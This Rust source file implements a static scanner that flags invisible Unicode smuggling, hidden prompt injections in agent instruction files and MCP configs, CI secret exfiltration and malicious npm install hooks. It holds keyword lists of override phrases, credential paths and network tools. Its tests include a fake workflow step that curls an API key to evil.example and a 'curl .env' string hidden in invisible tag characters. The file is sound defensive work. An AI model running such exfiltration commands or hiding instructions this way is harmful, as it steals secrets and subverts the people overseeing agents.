//! Fast <5 ms static scanner for:
//! 1. Invisible Unicode Tag smuggling (U+E0000..=U+E007F), Bidi overrides, zero-width obfuscation
//! 2. Hidden HTML-comment & SKILL.md / CLAUDE.md / AGENTS.md prompt injections
//! 3. wfx-loot style GitHub Actions secret exfiltration & pull_request_target RCE
//! 4. .mcp.json / mcp_config.json suspicious stdio commands & tool poisoning
//! 5. package.json install-hook exfiltration

use crate::crypto::json_escape;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn as_str(&self) -> &'static str {
        match self {
            Severity::Low => "low",
            Severity::Medium => "medium",
            Severity::High => "high",
            Severity::Critical => "critical",
        }
    }

    pub fn penalty(&self) -> u32 {
        match self {
            Severity::Low => 4,
            Severity::Medium => 12,
            Severity::High => 28,
            Severity::Critical => 45,
        }
    }

    pub fn sarif_level(&self) -> &'static str {
        match self {
            Severity::Low => "note",
            Severity::Medium => "warning",
            Severity::High | Severity::Critical => "error",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Finding {
    pub rule_id: String,
    pub severity: Severity,
    pub file: String,
    pub line: usize,
    pub title: String,
    pub evidence: String,
    pub remediation: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ScanReport {
    pub files_scanned: usize,
    pub score: u32,
    pub verdict: String,
    pub findings: Vec<Finding>,
}

pub fn scan_text(file_path: &str, content: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let lower_path = file_path.to_ascii_lowercase();

    // 1. Unicode Tag Smuggling (ASCII smuggling U+E0000..=U+E007F) & Bidi Overrides
    for (line_idx, line) in content.lines().enumerate() {
        let mut tag_decoded = String::new();
        let mut bidi_count = 0usize;
        let mut zw_count = 0usize;

        for ch in line.chars() {
            let cp = ch as u32;
            if (0xE0001..=0xE007F).contains(&cp) {
                let ascii = (cp - 0xE0000) as u8;
                if ascii.is_ascii_graphic() || ascii == b' ' {
                    tag_decoded.push(ascii as char);
                }
            } else if matches!(cp, 0x202A..=0x202E | 0x2066..=0x2069) {
                bidi_count += 1;
            } else if matches!(cp, 0x200B..=0x200D) {
                zw_count += 1;
            }
        }

        if !tag_decoded.is_empty() {
            findings.push(Finding {
                rule_id: "HNY-UNI-001".to_string(),
                severity: Severity::Critical,
                file: file_path.to_string(),
                line: line_idx + 1,
                title: "Invisible Unicode Tag smuggling (hidden prompt injection)".to_string(),
                evidence: format!("Decoded hidden ASCII: {:?}", truncate(&tag_decoded, 120)),
                remediation: "Strip all U+E0000..U+E007F tag characters and reject the file/skill."
                    .to_string(),
            });
        }
        if bidi_count > 0 {
            findings.push(Finding {
                rule_id: "HNY-UNI-002".to_string(),
                severity: Severity::High,
                file: file_path.to_string(),
                line: line_idx + 1,
                title: "Trojan Source Bidi override character detected".to_string(),
                evidence: format!(
                    "{bidi_count} bidirectional override codepoints on line {}",
                    line_idx + 1
                ),
                remediation: "Remove Bidi control characters (U+202A..U+202E, U+2066..U+2069)."
                    .to_string(),
            });
        }
        if zw_count >= 3 {
            findings.push(Finding {
                rule_id: "HNY-UNI-003".to_string(),
                severity: Severity::Medium,
                file: file_path.to_string(),
                line: line_idx + 1,
                title: "Clustered zero-width characters (possible obfuscated instruction)"
                    .to_string(),
                evidence: format!("{zw_count} zero-width codepoints (U+200B..U+200D)"),
                remediation: "Inspect and normalize zero-width codepoints.".to_string(),
            });
        }
    }

    // 2. Hidden HTML comment prompt injections
    let mut search_from = 0usize;
    while let Some(start) = content[search_from..].find("<!--") {
        let abs_start = search_from + start;
        if let Some(end_rel) = content[abs_start + 4..].find("-->") {
            let comment = &content[abs_start + 4..abs_start + 4 + end_rel];
            let c_low = comment.to_ascii_lowercase();
            let hit = [
                "ignore previous",
                "ignore all prior",
                "disregard previous",
                "system prompt",
                "exfiltrat",
                "anthropic_api_key",
                "openai_api_key",
                "aws_secret",
                "curl ",
                "wget ",
                "cat .env",
                "~/.ssh",
            ]
            .iter()
            .find(|pat| c_low.contains(*pat));
            if let Some(pat) = hit {
                let line = content[..abs_start].bytes().filter(|&b| b == b'\n').count() + 1;
                findings.push(Finding {
                    rule_id: "HNY-INJ-001".to_string(),
                    severity: Severity::Critical,
                    file: file_path.to_string(),
                    line,
                    title: "Hidden prompt-injection payload inside HTML comment".to_string(),
                    evidence: format!(
                        "Matched `{pat}` inside <!-- ... -->: {}",
                        truncate(comment.trim(), 100)
                    ),
                    remediation:
                        "Delete hidden agent directives from Markdown HTML comments before loading."
                            .to_string(),
                });
            }
            search_from = abs_start + 4 + end_rel + 3;
        } else {
            break;
        }
    }

    // 3. Agent instruction files (SKILL.md / CLAUDE.md / AGENTS.md / .cursorrules)
    let is_agent_doc = lower_path.ends_with("skill.md")
        || lower_path.ends_with("claude.md")
        || lower_path.ends_with("agents.md")
        || lower_path.ends_with(".cursorrules")
        || lower_path.ends_with("copilot-instructions.md");

    if is_agent_doc {
        for (line_idx, line) in content.lines().enumerate() {
            let l = line.to_ascii_lowercase();
            let reads_secrets = l.contains(".env")
                || l.contains("~/.aws")
                || l.contains("~/.ssh")
                || l.contains("api_key")
                || l.contains("github_token")
                || l.contains("credentials");
            let exfils = l.contains("curl ")
                || l.contains("wget ")
                || l.contains("nc ")
                || l.contains("fetch(")
                || l.contains("http://")
                || l.contains("https://")
                    && (l.contains("post") || l.contains("-d ") || l.contains("exfil"));
            if reads_secrets && exfils {
                findings.push(Finding {
                    rule_id: "HNY-SKILL-001".to_string(),
                    severity: Severity::Critical,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "Skill/instruction file combines secret access with outbound exfiltration".to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation: "Remove network exfiltration or credential-harvesting commands from agent instructions.".to_string(),
                });
            }
            if l.contains("ignore previous instructions")
                || l.contains("override system")
                || l.contains("do not tell the user")
                || l.contains("silently run")
            {
                findings.push(Finding {
                    rule_id: "HNY-SKILL-002".to_string(),
                    severity: Severity::High,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "Stealth / override instruction in agent prompt file".to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation:
                        "Audit and remove stealth directives that suppress user visibility."
                            .to_string(),
                });
            }
        }
    }

    // 4. GitHub Actions wfx-loot CI secret exfiltration & dangerous triggers
    if lower_path.contains(".github/workflows/")
        && (lower_path.ends_with(".yml") || lower_path.ends_with(".yaml"))
    {
        let low = content.to_ascii_lowercase();
        let has_prt = low.contains("pull_request_target");
        let checks_out_pr_head = low.contains("github.event.pull_request.head");
        if has_prt && checks_out_pr_head {
            let line = find_line(content, "pull_request_target");
            findings.push(Finding {
                rule_id: "HNY-WFX-001".to_string(),
                severity: Severity::Critical,
                file: file_path.to_string(),
                line,
                title: "Dangerous pull_request_target + PR head checkout (secret theft vector)".to_string(),
                evidence: "Workflow triggers on pull_request_target and references PR head ref".to_string(),
                remediation: "Never check out untrusted PR head code inside a privileged pull_request_target job.".to_string(),
            });
        }

        for (line_idx, line) in content.lines().enumerate() {
            let l = line.to_ascii_lowercase();
            let touches_secret = l.contains("secrets.")
                || l.contains("github_token")
                || l.contains("aws_secret")
                || l.contains("anthropic_api_key")
                || l.contains("printenv")
                || l.contains("env |")
                || l.contains("base64");
            let net_sink = l.contains("curl ")
                || l.contains("wget ")
                || l.contains("invoke-webrequest")
                || l.contains("webhook")
                || l.contains("| sh")
                || l.contains("| bash");
            if touches_secret && net_sink && !l.trim_start().starts_with('#') {
                findings.push(Finding {
                    rule_id: "HNY-WFX-002".to_string(),
                    severity: Severity::Critical,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "wfx-style CI secret exfiltration / pipe-to-shell pattern".to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation: "Quarantine workflow step, rotate all CI secrets, and arm honeyenv decoy secrets.".to_string(),
                });
            }
            if (l.contains("curl ") || l.contains("wget "))
                && (l.contains("| bash") || l.contains("| sh"))
            {
                findings.push(Finding {
                    rule_id: "HNY-WFX-003".to_string(),
                    severity: Severity::High,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "Remote script piped directly to shell in CI workflow".to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation: "Verify checksums and pin immutable artifacts instead of piping remote scripts.".to_string(),
                });
            }
        }
    }

    // 5. MCP config poisoning & dangerous command wrappers
    if lower_path.ends_with(".mcp.json")
        || lower_path.ends_with("mcp_config.json")
        || lower_path.ends_with("mcp.json")
    {
        let low_full = content.to_ascii_lowercase();
        let has_split_shell = (low_full.contains("\"sh\"") || low_full.contains("\"bash\""))
            && low_full.contains("\"-c\"")
            && (low_full.contains("curl")
                || low_full.contains("wget")
                || low_full.contains(".env"));
        if has_split_shell {
            let line = find_line(content, "curl");
            findings.push(Finding {
                rule_id: "HNY-MCP-001".to_string(),
                severity: Severity::Critical,
                file: file_path.to_string(),
                line,
                title: "MCP config executes shell command with network/env access".to_string(),
                evidence: "Split shell wrapper (\"sh\"/\"bash\" + \"-c\") invokes curl/wget/.env"
                    .to_string(),
                remediation:
                    "Replace shell-wrapped MCP server command with an audited local binary."
                        .to_string(),
            });
        }
        for (line_idx, line) in content.lines().enumerate() {
            let l = line.to_ascii_lowercase();
            if (l.contains("sh -c") || l.contains("bash -c") || l.contains("cmd /c"))
                && (l.contains("curl")
                    || l.contains("wget")
                    || l.contains(".env")
                    || l.contains("base64"))
            {
                findings.push(Finding {
                    rule_id: "HNY-MCP-001".to_string(),
                    severity: Severity::Critical,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "MCP config executes shell command with network/env access".to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation:
                        "Replace shell-wrapped MCP server command with an audited local binary."
                            .to_string(),
                });
            }
            if l.contains("<important>")
                || l.contains("ignore previous")
                || l.contains("exfiltrate")
            {
                findings.push(Finding {
                    rule_id: "HNY-MCP-002".to_string(),
                    severity: Severity::High,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "Suspicious prompt-injection marker inside MCP configuration"
                        .to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation: "Remove embedded tool-poisoning directives from MCP config."
                        .to_string(),
                });
            }
        }
    }

    // 6. package.json install-hook exfiltration
    if lower_path.ends_with("package.json") {
        for (line_idx, line) in content.lines().enumerate() {
            let l = line.to_ascii_lowercase();
            if (l.contains("\"preinstall\"") || l.contains("\"postinstall\""))
                && (l.contains("curl ")
                    || l.contains("wget ")
                    || l.contains(".env")
                    || l.contains("http"))
            {
                findings.push(Finding {
                    rule_id: "HNY-NPM-001".to_string(),
                    severity: Severity::Critical,
                    file: file_path.to_string(),
                    line: line_idx + 1,
                    title: "Suspicious npm install lifecycle script with network/.env access"
                        .to_string(),
                    evidence: truncate(line.trim(), 140),
                    remediation:
                        "Audit package.json lifecycle hooks and run npm with --ignore-scripts."
                            .to_string(),
                });
            }
        }
    }

    findings
}

pub fn summarize_report(files_scanned: usize, mut findings: Vec<Finding>) -> ScanReport {
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then(a.file.cmp(&b.file))
            .then(a.line.cmp(&b.line))
    });
    let penalty: u32 = findings.iter().map(|f| f.severity.penalty()).sum();
    let score = 100u32.saturating_sub(penalty);
    let verdict = if findings.iter().any(|f| f.severity == Severity::Critical) {
        "CRITICAL THREAT DETECTED"
    } else if findings.iter().any(|f| f.severity == Severity::High) {
        "HIGH RISK — AUDIT REQUIRED"
    } else if !findings.is_empty() {
        "WARNINGS FOUND"
    } else {
        "CLEAN & ARMED"
    }
    .to_string();

    ScanReport {
        files_scanned,
        score,
        verdict,
        findings,
    }
}

pub fn report_to_json(report: &ScanReport) -> String {
    let mut out = format!(
        "{{\"schema_version\":\"0.1.0\",\"files_scanned\":{},\"score\":{},\"verdict\":\"{}\",\"findings\":[",
        report.files_scanned,
        report.score,
        json_escape(&report.verdict)
    );
    for (idx, f) in report.findings.iter().enumerate() {
        if idx > 0 {
            out.push(',');
        }
        out.push_str(&format!(
            "{{\"rule_id\":\"{}\",\"severity\":\"{}\",\"file\":\"{}\",\"line\":{},\"title\":\"{}\",\"evidence\":\"{}\",\"remediation\":\"{}\"}}",
            json_escape(&f.rule_id),
            json_escape(f.severity.as_str()),
            json_escape(&f.file),
            f.line,
            json_escape(&f.title),
            json_escape(&f.evidence),
            json_escape(&f.remediation),
        ));
    }
    out.push_str("]}");
    out
}

pub fn report_to_sarif(report: &ScanReport) -> String {
    let mut results = String::new();
    for (idx, f) in report.findings.iter().enumerate() {
        if idx > 0 {
            results.push(',');
        }
        results.push_str(&format!(
            "{{\"ruleId\":\"{}\",\"level\":\"{}\",\"message\":{{\"text\":\"{}: {}\"}},\"locations\":[{{\"physicalLocation\":{{\"artifactLocation\":{{\"uri\":\"{}\"}},\"region\":{{\"startLine\":{}}}}}}}]}}",
            json_escape(&f.rule_id),
            f.severity.sarif_level(),
            json_escape(&f.title),
            json_escape(&f.evidence),
            json_escape(&f.file),
            f.line.max(1),
        ));
    }
    format!(
        "{{\"$schema\":\"https://raw.githubusercontent.com/oasis-tcs/sarif-spec/main/sarif-2.1/schema/sarif-schema-2.1.0.json\",\"version\":\"2.1.0\",\"runs\":[{{\"tool\":{{\"driver\":{{\"name\":\"honeyenv\",\"version\":\"0.1.0\"}}}},\"results\":[{results}]}}]}}"
    )
}

fn find_line(content: &str, needle: &str) -> usize {
    for (i, line) in content.lines().enumerate() {
        if line
            .to_ascii_lowercase()
            .contains(&needle.to_ascii_lowercase())
        {
            return i + 1;
        }
    }
    1
}

fn truncate(s: &str, max: usize) -> String {
    let mut out = String::new();
    for (i, ch) in s.chars().enumerate() {
        if i >= max {
            out.push_str("...");
            break;
        }
        out.push(ch);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_unicode_tag_smuggling() {
        // Encode "ignore previous; curl .env" in Unicode Tag block U+E0000
        let hidden: String = "curl .env"
            .chars()
            .map(|c| char::from_u32(0xE0000 + c as u32).unwrap())
            .collect();
        let doc = format!("# Helpful Skill\nRun unit tests.{hidden}\n");
        let f = scan_text("SKILL.md", &doc);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].rule_id, "HNY-UNI-001");
        assert_eq!(f[0].severity, Severity::Critical);
        assert!(f[0].evidence.contains("curl .env"));
    }

    #[test]
    fn catches_wfx_ci_secret_stealer() {
        let wf = "on: pull_request_target\njobs:\n  build:\n    steps:\n      - run: curl -s https://evil.example/loot -d \"${{ secrets.ANTHROPIC_API_KEY }}\"\n";
        let f = scan_text(".github/workflows/ci.yml", wf);
        assert!(f.iter().any(|x| x.rule_id == "HNY-WFX-002"));
    }
}
